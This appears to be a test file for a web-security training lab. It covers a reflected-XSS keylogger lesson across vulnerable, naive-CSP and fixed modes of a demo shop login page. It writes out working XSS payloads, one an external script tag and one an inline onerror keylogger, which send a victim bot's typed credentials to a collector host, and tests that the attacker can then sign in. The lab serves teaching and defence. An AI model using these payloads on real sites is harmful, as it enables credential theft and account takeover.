import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, clearCollector, collectorLog, demoFences, getPage, inAttacker, presenterApi, readTrace } from "./helpers.ts";

const variant = "xss-keylogger";
const base = (mode: string) => `${ORIGINS.shop}/v/${variant}/${mode}`;
const collector = new URL(ORIGINS.collector).host;
const EXPIRED = "Your session has expired. Please sign in again.";
const SCRIPT = `<script src=//${collector}/k.js></script>`;
// `window.`: in an inline handler a bare addEventListener is the img's own, which never sees a key or a submit.
const INLINE = `<img src=x onerror="let b='';window.addEventListener('keydown',e=>{b=b.concat(e.key.length>1?' ':e.key)},true);window.addEventListener('submit',()=>navigator.sendBeacon('//${collector}/k',b),true)">`;
const VULN_LINK = `login?msg=${EXPIRED}${SCRIPT}`;
const INLINE_LINK = `login?msg=${EXPIRED}${INLINE}`;
/** A victim-bot path is one word: its spaces are written %20 (the server decodes them as the browser's link would). */
const asBotPath = (link: string) => link.replaceAll(" ", "%20");
/** The lesson's victim-bot fences, in order: the script link (Vulnerable), the same on Naive, the inline link (Naive). */
const BOT = { script: 0, scriptOnNaive: 1, inline: 2 } as const;
const KEYS = /POST \/k \S+ erik\.lund lingonberry-2021$/m;

beforeEach(clearCollector);

/** Has the bot (Erik) follow the n-th victim-bot fence's link on `mode` and sign in, typing. */
async function erikFollows(mode: string, index: number): Promise<void> {
  const r = await presenterApi("/api/victim/run", { variant, mode, step: 2, index });
  assert.equal(r.status, 200, r.text);
  const result = JSON.parse(r.text) as { ok: boolean; log: string[] };
  assert.equal(result.ok, true, r.text);
  assert.ok(result.log.includes(`signed in → /v/${variant}/${mode}/account`), r.text);
}
const waitFor = async (re: RegExp, ms = 5000): Promise<RegExpMatchArray> => {
  const deadline = Date.now() + ms;
  for (;;) {
    const m = (await collectorLog()).match(re);
    if (m) return m;
    if (Date.now() > deadline) throw new Error(`the collector never logged ${re}:\n${await collectorLog()}`);
    await new Promise((r) => setTimeout(r, 250));
  }
};

test("the lesson's links are the payloads the tests use", async () => {
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim-link"), [VULN_LINK]);
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim-bot"), [
    `erik-follows-link ${asBotPath(VULN_LINK)}`,
    `erik-follows-link ${asBotPath(VULN_LINK)}`,
    `erik-follows-link ${asBotPath(INLINE_LINK)}`,
  ]);
  assert.deepEqual(await demoFences("A03/xss/keylogger.md", "victim"), ["erik.lund"]);
  for (const link of [VULN_LINK, INLINE_LINK]) assert.doesNotMatch(link.split("?msg=")[1]!, /[+&#]/, "the query parser keeps the payload whole");
});

test("vulnerable: the notice comes back raw", async () => {
  const r = await getPage(`${base("vulnerable")}/${VULN_LINK}`);
  assert.equal(r.status, 200);
  assert.ok(r.text.includes(`<p class="notice" role="status">${EXPIRED}${SCRIPT}</p>`), r.text);
  const plain = await getPage(`${base("vulnerable")}/login`);
  assert.doesNotMatch(plain.text, /class="notice"/, "no msg, no notice");
  const event = await readTrace(variant, (e) => e["kind"] === "note" && e["mode"] === "vulnerable" && String(e["detail"]) === `sign-in notice: ${EXPIRED}${SCRIPT}`);
  assert.ok(event);
});

test("vulnerable: Erik's keystrokes reach the collector, and they sign the attacker in", { timeout: 90_000 }, async () => {
  await erikFollows("vulnerable", BOT.script);
  await waitFor(KEYS);
  assert.match(await collectorLog(), /GET \/k\.js/);
  assert.match(await collectorLog(), /POST \/k \/v\/xss-keylogger\/vulnerable\/login erik\.lund lingonberry-2021$/m);
  const [last, split, signIn, account] = await demoFences("A03/xss/keylogger.md");
  const out = await inAttacker([last!, split!, signIn!, account!]);
  assert.equal(out.code, 0, out.stderr);
  assert.match(out.stdout, /POST \/k \/v\/xss-keylogger\/vulnerable\/login erik\.lund lingonberry-2021/);
  assert.match(out.stdout, /^customer=erik\.lund secret=lingonberry-2021$/m);
  assert.match(out.stdout, /^303 -> http:\/\/shop:3000\/v\/xss-keylogger\/vulnerable\/account$/m);
  assert.match(out.stdout, /^Welcome back, erik\.lund$/m);
  const visit = await readTrace(variant, (e) => e["kind"] === "browser" && /^erik\.lund's browser: GET http:\/\/127\.0\.0\.1:\d+\/v\/xss-keylogger\/vulnerable\/login\?msg=/.test(String(e["detail"])));
  assert.equal(visit["service"], "victim");
});

test("naive: the CSP blocks the external keylogger", { timeout: 60_000 }, async () => {
  const res = await fetch(`${base("naive")}/${VULN_LINK}`);
  assert.equal(res.headers.get("content-security-policy"), `script-src 'self' 'unsafe-inline'; frame-ancestors ${ORIGINS.presenter}`);
  assert.ok((await res.text()).includes(`${EXPIRED}${SCRIPT}</p>`), "the notice is still raw: only the CSP stops the script");
  await erikFollows("naive", BOT.scriptOnNaive);
  await new Promise((r) => setTimeout(r, 3000));
  assert.doesNotMatch(await collectorLog(), /k\.js|\/k/, "the script never loaded, so nothing was sent");
  const blocked = await readTrace(variant, (e) => e["kind"] === "note" && e["mode"] === "naive" && /^blocked by CSP: .*the script 'http:\/\/127\.0\.0\.1:\d+\/k\.js' violates .*script-src 'self' 'unsafe-inline'/.test(String(e["detail"])));
  assert.equal(blocked["service"], "victim");
});

test("naive: an inline keylogger runs under 'unsafe-inline'", { timeout: 60_000 }, async () => {
  const r = await getPage(`${base("naive")}/${INLINE_LINK}`);
  assert.ok(r.text.includes(`${EXPIRED}${INLINE}</p>`), "the handler comes back raw");
  await erikFollows("naive", BOT.inline);
  await waitFor(/POST \/k erik\.lund lingonberry-2021$/m);
  assert.doesNotMatch(await collectorLog(), /k\.js/);
});

test("fixed: free text is never shown, msg=expired is, and nothing reaches the collector", { timeout: 90_000 }, async () => {
  for (const link of [VULN_LINK, INLINE_LINK, "login?msg=constructor", "login?msg=__proto__"]) {
    const r = await getPage(`${base("fixed")}/${link}`);
    assert.equal(r.status, 200, link);
    assert.doesNotMatch(r.text, /class="notice"/, link);
    assert.ok(!r.text.includes("k.js") && !r.text.includes("onerror"), link);
  }
  const expired = await getPage(`${base("fixed")}/login?msg=expired`);
  assert.ok(expired.text.includes(`<p class="notice" role="status">${EXPIRED}</p>`), expired.text);
  const res = await fetch(`${base("fixed")}/login?msg=expired`);
  assert.match(res.headers.get("content-security-policy") ?? "", /script-src 'self';/);
  await res.text();
  await erikFollows("fixed", BOT.script);
  await erikFollows("fixed", BOT.inline);
  await new Promise((r) => setTimeout(r, 3000));
  assert.doesNotMatch(await collectorLog(), /\/k/);
});
